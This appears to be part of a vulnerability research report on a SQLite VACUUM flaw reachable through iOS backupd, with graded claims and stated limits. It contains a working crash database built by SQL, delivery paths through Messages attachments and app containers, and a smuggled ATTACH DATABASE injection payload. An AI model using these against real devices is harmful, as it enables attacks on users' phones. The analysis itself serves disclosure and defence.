Generated artifact `o1prep.db` (20,480 bytes, sha256 `770c5c3ac28d2a9e166af8d69c49621da1b75dfaea9ff88e001c8b58253b66ab`).

### 4.2 Local validation (same source id as iOS 27.3.1)

- `/usr/bin/sqlite3` reports `3.54.0 2026-04-09 12:25:13 8fa8248e…aapl` (identical source id to
  `libsqlite3_24C101.dylib`).
- `sqlite3 o1in.db "VACUUM;"` → **SIGSEGV, exit 139**.
- `sqlite3 "file:o1in.db?mode=ro" "VACUUM \"main\" INTO 'out.db';"` → **SIGSEGV, exit 139**.
- C harness linked against `/usr/lib/libsqlite3.dylib` (same version string/source id; macOS current
  version 402.0.0 vs iOS 408.0.0) simulating backupd:
  - `sqlite3_open_v2(READONLY)` → rc 0;
  - `PRAGMA page_count` → rc 11 (`malformed database schema (tr)`);
  - `PRAGMA freelist_count` → rc 0;
  - `sqlite3_file_control(dst,"main",0x66,src)` → rc 0 (copy succeeds);
  - `VACUUM "main" INTO '<tmp>'` → **SIGSEGV, exit 139**;
  - exact archive op 2 sequence on the copied DB (`select name,sql from sqlite_master where type='index'
    and rootpage != 0` → rc 11; `BEGIN EXCLUSIVE` → rc 0; `COMMIT` → rc 0; **`VACUUM`**) → **SIGSEGV,
    exit 139**.
- The upstream fix (Dec 18/19) makes VACUUM execute only `"CREATE TABLE "`, `"CREATE INDEX "`,
  `"CREATE UNIQUE INDEX "`, `"INSERT INTO "` schema text and calls `sqlite3VtabRollback(db)` before
  closing the vacuum DB; on fixed builds the trigger row is ignored and VACUUM completes.

### 4.3 Device test design (no device run here)

1. **Build the DB on the Mac** with the SQL in §4.1 using `/usr/bin/sqlite3` (or Python's SQLite, as
   long as the resulting `sqlite_schema` rows are as specified). Verify with a raw page/schema check
   (e.g. `sqlite3 file:o1prep.db?mode=ro "SELECT type,name,tbl_name,rootpage,sql FROM sqlite_schema"`
   will fail with malformed schema on 3.54.0; that is expected). Keep a copy before any VACUUM.
2. **Vector A (pre-27.3.1 / vulnerable build):** place `o1prep.db` in a backed-up Messages folder on a
   test device at 27.0–27.3 (e.g. `/var/mobile/Library/SMS/Attachments/xx/o1prep.db` via a test
   message attachment or a root shell in a lab device), then trigger:
   - a local Finder/iTunes backup (`MBDriveBackupEngine fileHandleWithPath:` → non-device-transfer
     compact → `VACUUM "main" INTO`), or
   - an iCloud backup (`MBUploadAssets`/`MBCKFile` → scrub/compact/archive op 2 → VACUUM).
   Expect `backupd` to crash (SIGSEGV) in libsqlite3; check `/var/mobile/Library/Logs/CrashReporter`
   for a `backupd` crash whose stack contains `sqlite3RunVacuum` / `VACUUM`.
3. **Vector B (27.3.1, app-container path):** install a test app that writes the same DB into its own
   `Documents/o1prep.db` and wait for backup. On 27.3.1 the 5 Messages folders are skipped by the
   predicate, but `AppDomain-<bundle>` is not in the dictionary (doc 91) → `isSQLiteFile` returns 1 →
   the same VACUUM path runs. Expect the same `backupd` crash on 27.3.1 if the bug is reachable via
   app containers (the predicate does not cover `AppDomain-*`).
4. **Negative control:** on 27.3.1 with the DB in a Messages folder, `backupd` should log
   `=scanning= Backing up file directly: %@` and back it up raw without crashing (predicate returns 0).
5. **Optional SQL-injection oracle (candidate #2):** craft a DB with a `type='index'` row whose `sql`
   is `CREATE INDEX i ON t(a);\nATTACH DATABASE '/var/mobile/Library/SMS/Attachments/pwn.db' AS p;
   CREATE TABLE p.x(y);` (or another root-writable path), back it up (archive op 2 stores the index SQL
   in the archive header), then restore/migrate and check whether the file is created as root. This
   tests `_sqlite3_apple_unarchive`'s `sqlite3_exec` execution of index SQL.
6. **WAL/journal oracle (if multi-file delivery is possible):** pair a valid SQLite DB with a crafted
   `-wal`/`-shm` (e.g. WAL header page-size field 0, valid checksum, no frames) or a `-journal` with a
   crafted super-journal trailer; opening read-only + REPLACE_DATABASE/copy should hit the pre-fix
   `wal.c`/`pager.c` bugs absent from Apple 3.54.0.

---

## 5. Grades and limits

| Claim | Grade | Receipt |
|---|---|---|
| 27.3 and 27.3.1 `libsqlite3.dylib` byte-identical; no SQLite fix in 27.3.1 | PROVEN | sha256 `7d0cfeb4…` both; ipsw-diffs updated-DSC list |
| iOS libsqlite3 = `3.54.0`, source id `2026-04-09 12:25:13 8fa8248e…aapl`; predates 3.54.0 upstream (Oct 9) and 3.55.0 (Dec 7) | PROVEN | strings + release notes; source id date 44 min after 3.53.0 |
| MobileBackup framework dylib only version-bumped 24C69 → 24C101 | PROVEN | symbol set identical, strings diff only `PROJECT:MobileBackup-3039.60.5` → `3039.62.1` |
| backupd's SQLite processing = READONLY open + PRAGMAs + `_sqlite3_db_copy_compact` (`VACUUM INTO`) / `SQLITE_REPLACE_DATABASE` / `wal_checkpoint_v2`; archive op 1 dump / op 2 copy + `VACUUM` | PROVEN | decompile `0x1001675a0/0x1001679d0/0x100168448/0x100091588/0x1001cddf0/0x1001fd524`; `0x19e800b18`, `0x19e820edc`, `0x19e8025d8` |
| Apple libsqlite3 `execSql` still accepts any schema text starting `CRE`/`INS` (old check), not the Dec 19 `CREATE TABLE/INDEX/…` restriction | PROVEN | `sub_19e854714` decompile: byte tests `0x49/0x4e/0x53` and `0x43/0x52/0x45` |
| Apple libsqlite3 `sqlite3RunVacuum` lacks `sqlite3VtabRollback(db)` before closing vacuum DB | PROVEN | end-of-vacuum `L_19e84bd74` decompile (`sqlite3BtreeClose` via `sub_19e7e744c` with no vtab rollback) |
| Apple `sqlite3InitCallback` accepts surplus SQL text after CREATE in `sqlite_schema.sql` | PROVEN | `sub_19e7a3164` passes `pzTail=0` to `sub_19e7986d8`; local DB with trailing `; SELECT 'hi!'` reopens on 3.54.0 |
| Crafted DB (schema row type='index' + CREATE TRIGGER + R-Tree row rootpage=2) crashes Apple 3.54.0 VACUUM and VACUUM INTO with SIGSEGV | PROVEN | local `/usr/bin/sqlite3` 3.54.0 `8fa8248e…aapl` exit 139; C harness to `/usr/lib/libsqlite3.dylib` exit 139; DB sha256 `770c5c3a…` |
| Same crash reachable in `backupd` during backup (non-device-transfer `MBDriveBackupEngine` compact → `VACUUM INTO`; archive op 2 → `VACUUM`; scrub/compact paths) | CONFIRMED (code path) / SHAPE (device run) | backupd decompile call chain; no device run |
| VACUUM schema injection + R-Tree UAF is the exact in-the-wild CVE-2026-145459 bug | SHAPE (most promising) | advisory + CWE-89 + timing + missing fixes; exact exploit chain not observable statically |
| `sqlite3_autoindex_*` collision UAF/OOB present in Apple 3.54.0 | CONFIRMED (pre-fix source/version) / SHAPE (exploit) | upstream commit `e6289517ea` (Dec 8); local 3.54.0 CLI gave `out of memory (7)` not a crash |
| Archive/unarchive SQL execution of attacker `sqlite_schema.sql` (surplus SQL) on restore | CONFIRMED (code) / SHAPE (exploited vector) | `_sqlite3_apple_unarchive` type 4/5 decompile; surplus-SQL acceptance proven |
| CWE-89 (SQL Injection) assigned to CVE-2026-145459 | CONFIRMED (advisory metadata) | NVD/CISA-ADP record (Secondary), Apple CNA has no CWE |
| `backupd`/`BackupAgent2` have no `aocp-client` (unchanged from doc 91) | PROVEN | doc 91 entitlements check |

**Limits.** (1) The exact memory-corruption primitive used by the in-the-wild actor is not disclosed by
Apple; we identify the vulnerable code and a deterministic crash oracle, not a full exploit chain.
(2) We decompiled `libsqlite3_24C65.dylib` (same source id `8fa8248e…`) and verified the 27.3/27.3.1
extracts are byte-identical (`7d0cfeb4…`) with the same exported symbol addresses; the local crash was
reproduced on macOS's 3.54.0 build with the identical source id, but macOS's `libsqlite3.dylib` current
version is `402.0.0` vs iOS `408.0.0` (the decompiled iOS code matches the pre-fix source, so the
behavior is expected to be identical on iOS). (3) The device test is designed but not run (no device
access in this run); whether `backupd`'s crash is a clean SIGSEGV or a survivable heap corruption depends
on the allocator/heap state on iOS. (4) The `AppDomain-*` path on 27.3.1 is unchanged code, but a
third-party app still has to place the DB in its own container (no remote 0-click on 27.3.1 via the
gated five folders). (5) The SQLite source comparisons used upstream `sqlite.org` amalgamations and the
GitHub mirror; exact upstream commit hashes for Apple's fork base are not in the artifacts.

**Reproduce (static/local):**
```sh
# 1. Confirm 27.3 vs 27.3.1 libsqlite3 identity (extract via ipsw dyld extract from the 27.3/27.3.1 URLs)
shasum -a 256 273sql69/libsqlite3.dylib 2731_sql/libsqlite3.dylib
# 2. Decompile the pre-fix functions with zword (libsqlite3_24C65.dylib / 27.3.1 dylib, same source id)
#    sqlite3InitCallback 0x19e7a3164 (pzTail=0), sqlite3RunVacuum 0x19e84b738, execSql 0x19e854714
# 3. Build the crash DB and reproduce the SIGSEGV on Apple's 3.54.0:
sqlite3 o1prep.db <<'SQL'
PRAGMA writable_schema=ON;
CREATE TABLE t(a);
INSERT INTO t VALUES(1);
CREATE VIRTUAL TABLE r USING rtree(id, x0, x1);
UPDATE sqlite_schema SET rootpage=2 WHERE name='r';
DELETE FROM sqlite_schema WHERE name GLOB 'r_*';
INSERT INTO sqlite_schema VALUES('index', 'tr', 't', 0,
  'CREATE TRIGGER tr AFTER INSERT ON t BEGIN INSERT INTO r VALUES(1,0,1); END');
PRAGMA writable_schema=RESET;
SQL
cp o1prep.db o1in.db
sqlite3 "file:o1in.db?mode=ro" "VACUUM \"main\" INTO 'out.db';"   # expect exit 139
# 4. Upstream fix references (SQLite GitHub mirror / sqlite.org):
#    e6289517ea (autoindex OOB, Dec 8), 61978d90eb (surplus SQL, Oct 2),
#    41c2195238 / 07d717b6f7 (VACUUM vtab rollback), acebb1be43 / 077dcbfba7 (VACUUM prefix check),
#    7379e92434 (VACUUM RETURNING), e5bf119821 / 124f449319 / ac1dd97f22 (WAL), e1233bb609 / dacabb4a33 (super-journal).
```
